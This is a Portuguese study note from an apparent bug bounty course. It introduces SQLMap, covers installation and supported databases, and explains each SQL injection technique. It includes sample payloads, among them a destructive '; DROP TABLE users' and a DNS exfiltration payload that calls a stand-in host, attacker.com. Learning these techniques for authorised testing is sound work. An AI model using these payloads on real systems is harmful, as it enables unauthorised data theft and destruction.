---
tipo: curso
notion_id: 1c3b843c69aa81678f8cff6e5e216ef3
fonte_url: https://app.notion.com/p/1c3b843c69aa81678f8cff6e5e216ef3
titulo_original: SQLMap Overview
caminho_original:
- GDS Defence
- Conteúdo
- Cursos
- Cursos
- Bug Bounty Course
- Bug Bounty Hunter Courses Notes
- SQLMap Essentials
- SQLMap Notes
tags_originais:
- Introduction
ultima_edicao_origem: '2025-03-27T17:41:19.188Z'
tags:
- area/red-team-e-avaliacao-de-seguranca
- tipo/curso
- origem/gds-defence
- estudo/aula
- tema/seguranca-web
estado_importacao: completa
fonte_exportacao: 99 - Anexos/GDS Defence/Conteúdo/Cursos/Cursos/Bug Bounty Course/Bug Bounty Hunter Courses Notes/SQLMap Essentials/SQLMap Notes/SQLMap Overview 1c3b843c69aa81678f8cff6e5e216ef3.md
cobertura_conteudo: completa
responsavel: gds_area_14
revisao_tecnica: pendente
estado_pendencia: em_revisao
pendencias:
- Revisar precisão técnica, atualização e correspondência com a fonte antes do fechamento.
papel_estudo: aula
curso: Bug Bounty Course
modulo: SQLMap Essentials
---
# SQLMap Overview

[[14 - Red Team e avaliação de segurança/Cursos/Bug Bounty Course/00 - Curso - Bug Bounty Course#SQLMap Essentials|Bug Bounty Course]]

Tags: Introduction
Página: 1

### SQLMap: Ferramenta de Teste de Penetração para Injeção SQL

O SQLMap é uma ferramenta gratuita e de código aberto de teste de penetração escrita em Python, que automatiza o processo de detecção e exploração de falhas de injeção SQL (SQLi). O SQLMap tem sido continuamente desenvolvido desde 2006 e ainda é mantido hoje.

### Visão Geral do SQLMap

```
Gabriel D@htb[/htb]$ python sqlmap.py -u 'http://inlanefreight.htb/page.php?id=5'

       ___
       __H__
 ___ ___[']_____ ___ ___  {1.3.10.41#dev}
|_ -| . [']     | .'| . |
|___|_  ["]_|_|_|__,|  _|
      |_|V...       |_|   http://sqlmap.org

[!] legal disclaimer: Usage of sqlmap for attacking targets without prior mutual consent is illegal. It is the end user's responsibility to obey all applicable local, state and federal laws. Developers assume no liability and are not responsible for any misuse or damage caused by this program

[*] starting at 12:55:56

[12:55:56] [INFO] testing connection to the target URL
[12:55:57] [INFO] checking if the target is protected by some kind of WAF/IPS/IDS
[12:55:58] [INFO] testing if the target URL content is stable
[12:55:58] [INFO] target URL content is stable
[12:55:58] [INFO] testing if GET parameter 'id' is dynamic
[12:55:58] [INFO] confirming that GET parameter 'id' is dynamic
[12:55:59] [INFO] GET parameter 'id' is dynamic
[12:55:59] [INFO] heuristic (basic) test shows that GET parameter 'id' might be injectable (possible DBMS: 'MySQL')
[12:56:00] [INFO] testing for SQL injection on GET parameter 'id'
<...SNIP...>
```

O SQLMap vem com um poderoso motor de detecção, numerosos recursos e uma ampla gama de opções e configurações para ajustar muitos de seus aspectos, como:

- Conexão de Alvo
- Detecção de Injeção
- Identificação de Banco de Dados
- Enumeração
- Otimização
- Detecção e Bypass de Proteção usando scripts "tamper"
- Recuperação de Conteúdo de Banco de Dados
- Acesso ao Sistema de Arquivos
- Execução de Comandos do Sistema Operacional (OS)

### Instalação do SQLMap

O SQLMap já vem pré-instalado no seu Pwnbox e na maioria dos sistemas operacionais focados em segurança. O SQLMap também pode ser encontrado nas bibliotecas de muitas distribuições Linux. Por exemplo, no Debian, ele pode ser instalado com:

```
Gabriel D@htb[/htb]$ sudo apt install sqlmap
```

Se quisermos instalar manualmente, podemos usar o seguinte comando no terminal Linux ou na linha de comando do Windows:

```
Gabriel D@htb[/htb]$ git clone --depth 1 https://github.com/sqlmapproject/sqlmap.git sqlmap-dev
```

Depois disso, o SQLMap pode ser executado com:

```
Gabriel D@htb[/htb]$ python sqlmap.py
```

### Bancos de Dados Suportados

O SQLMap possui o maior suporte para sistemas de gerenciamento de banco de dados (DBMS) de qualquer outra ferramenta de exploração SQL. O SQLMap oferece suporte total aos seguintes DBMS:

- MySQL
- Oracle
- PostgreSQL
- Microsoft SQL Server
- SQLite
- IBM DB2
- Microsoft Access
- Firebird
- Sybase
- SAP MaxDB
- Informix
- MariaDB
- HSQLDB
- CockroachDB
- TiDB
- MemSQL
- H2
- MonetDB
- Apache Derby
- Amazon Redshift
- Vertica, Mckoi
- Presto
- Altibase
- MimerSQL
- CrateDB
- Greenplum
- Drizzle
- Apache Ignite
- Cubrid
- InterSystems Cache
- IRIS
- eXtremeDB
- FrontBase

A equipe do SQLMap também trabalha para adicionar e suportar novos DBMSes periodicamente.

### Tipos de Injeção SQL Suportados

O SQLMap é a única ferramenta de teste de penetração que pode detectar e explorar corretamente todos os tipos conhecidos de SQLi. Podemos ver os tipos de injeções SQL suportados pelo SQLMap com o comando `sqlmap -hh`:

```
Gabriel D@htb[/htb]$ sqlmap -hh
...SNIP...
  Techniques:
    --technique=TECH..  SQL injection techniques to use (default "BEUSTQ")
```

Os caracteres das técnicas `BEUSTQ` referem-se aos seguintes:

- **B:** Boolean-based blind
- **E:** Error-based
- **U:** Union query-based
- **S:** Stacked queries
- **T:** Time-based blind
- **Q:** Inline queries

### Injeção SQL Cega Baseada em Booleanos

Exemplo de Injeção SQL Cega Baseada em Booleanos:

```sql
AND 1=1
```

O SQLMap explora vulnerabilidades de Injeção SQL Cega Baseada em Booleanos através da diferenciação de resultados de consultas TRUE e FALSE, recuperando efetivamente 1 byte de informação por solicitação. A diferenciação é baseada na comparação das respostas do servidor para determinar se a consulta SQL retornou TRUE ou FALSE. Isso varia de comparações fuzzy de conteúdo de resposta bruto, códigos HTTP, títulos de páginas, texto filtrado e outros fatores.

- **Resultados TRUE:** Geralmente baseados em respostas que não têm ou têm diferenças marginais em relação à resposta regular do servidor.
- **Resultados FALSE:** Baseados em respostas com diferenças substanciais em relação à resposta regular do servidor.

A Injeção SQL Cega Baseada em Booleanos é considerada o tipo mais comum de SQLi em aplicações web.

### Injeção SQL Baseada em Erros

Exemplo de Injeção SQL Baseada em Erros:

```sql
AND GTID_SUBSET(@@version,0)
```

Se os erros do sistema de gerenciamento de banco de dados (DBMS) forem retornados como parte da resposta do servidor para qualquer problema relacionado ao banco de dados, há uma probabilidade de que possam ser usados para carregar os resultados das consultas solicitadas. Nesse caso, payloads especializados para o DBMS atual são usados, direcionando as funções que causam comportamentos anormais conhecidos. O SQLMap possui a lista mais abrangente de payloads relacionados e cobre a Injeção SQL Baseada em Erros para os seguintes DBMSes:

- MySQL
- PostgreSQL
- Oracle
- Microsoft SQL Server
- Sybase
- Vertica
- IBM DB2
- Firebird
- MonetDB

A Injeção SQL Baseada em Erros é considerada mais rápida do que todos os outros tipos, exceto a baseada em consulta UNION, porque pode recuperar uma quantidade limitada (por exemplo, 200 bytes) de dados chamados "chunks" através de cada solicitação.

### Injeção SQL Baseada em Consulta UNION

Exemplo de Injeção SQL Baseada em Consulta UNION:

```sql
UNION ALL SELECT 1,@@version,3
```

Com o uso de UNION, geralmente é possível estender a consulta original (vulnerável) com os resultados das declarações injetadas. Dessa forma, se os resultados da consulta original forem renderizados como parte da resposta, o invasor pode obter resultados adicionais das declarações injetadas na própria resposta da página. Este tipo de injeção SQL é considerado o mais rápido, pois, no cenário ideal, o invasor poderia obter o conteúdo da tabela de interesse do banco de dados inteiro com uma única solicitação.

### Consultas Empilhadas

Exemplo de Consultas Empilhadas:

```sql
; DROP TABLE users
```

Empilhar consultas SQL, também conhecido como "piggy-backing", é a forma de injetar declarações SQL adicionais após a vulnerável. No caso de haver um requisito para execução de declarações não-query (por exemplo, INSERT, UPDATE ou DELETE), o empilhamento deve ser suportado pela plataforma vulnerável (por exemplo, Microsoft SQL Server e PostgreSQL suportam por padrão). O SQLMap pode usar tais vulnerabilidades para executar declarações não-query executadas em recursos avançados (por exemplo, execução de comandos do SO) e recuperação de dados de forma semelhante aos tipos de injeção SQL cega baseada em tempo.

### Injeção SQL Cega Baseada em Tempo

Exemplo de Injeção SQL Cega Baseada em Tempo:

```sql
AND 1=IF(2>1,SLEEP(5),0)
```

O princípio da Injeção SQL Cega Baseada em Tempo é similar ao da Injeção SQL Cega Baseada em Booleanos, mas aqui o tempo de resposta é usado como fonte para a diferenciação entre TRUE ou FALSE.

- **Resposta TRUE:** Geralmente caracterizada pela diferença perceptível no tempo de resposta em comparação com a resposta regular do servidor.
- **Resposta FALSE:** Deve resultar em um tempo de resposta indistinguível dos tempos de resposta regulares.

A Injeção SQL Cega Baseada em Tempo é consideravelmente mais lenta do que a Injeção SQL Cega Baseada em Booleanos, já que consultas resultando em TRUE atrasariam a resposta do servidor. Este tipo de SQLi é usado em casos onde a Injeção SQL Cega Baseada em Booleanos não é aplicável. Por exemplo, no caso de a declaração SQL vulnerável ser uma não-query (por exemplo, INSERT, UPDATE ou DELETE), executada como parte da funcionalidade auxiliar sem qualquer efeito no processo de renderização da página, a Injeção SQL Baseada em Tempo é usada por necessidade, já que a Injeção SQL Cega Baseada em Booleanos não funcionaria neste caso.

### Consultas Inline

Exemplo de Consultas Inline:

```sql
SELECT (SELECT @@version) from
```

Este tipo de injeção embute uma consulta dentro da consulta original. Tal SQL injection é incomum, pois necessita que o aplicativo web vulnerável seja escrito de uma certa maneira. Ainda assim, o SQLMap suporta este tipo de SQLi.

### Injeção SQL Out-of-band

Exemplo de Injeção SQL Out-of-band:

```sql
LOAD_FILE(CONCAT('\\\\',@@version,'.attacker.com\\README.txt'))
```

Este é considerado um dos tipos mais avançados de SQLi, usado em casos onde todos os outros tipos são ou não suportados pela aplicação web vulnerável ou são muito lentos (por exemplo, SQLi cega baseada em tempo). O SQLMap suporta SQLi out-of-band através da "exfiltração DNS", onde consultas solicitadas são recuperadas através do tráfego DNS.

Ao executar o SQLMap no servidor DNS para o domínio sob controle (por exemplo, .attacker.com), o SQLMap pode realizar o ataque forçando o servidor a solicitar subdomínios inexistentes (por exemplo, foo.attacker.com), onde foo seria a resposta SQL que queremos receber. O SQLMap pode então coletar essas solicitações DNS com erro e coletar a parte foo, para formar toda a resposta SQL.
